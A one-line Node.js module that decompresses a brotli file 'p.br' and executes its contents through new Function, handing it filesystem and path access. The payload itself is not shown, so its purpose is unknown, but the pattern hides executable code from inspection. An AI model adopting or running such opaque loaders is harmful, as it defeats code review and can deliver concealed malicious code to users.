import*as F from"node:fs";import*as P from"node:path";import*as Z from"node:zlib";new Function("J","Q",Z.brotliDecompressSync(F.readFileSync(new URL("p.br",import.meta.url)))+"")(F,P)
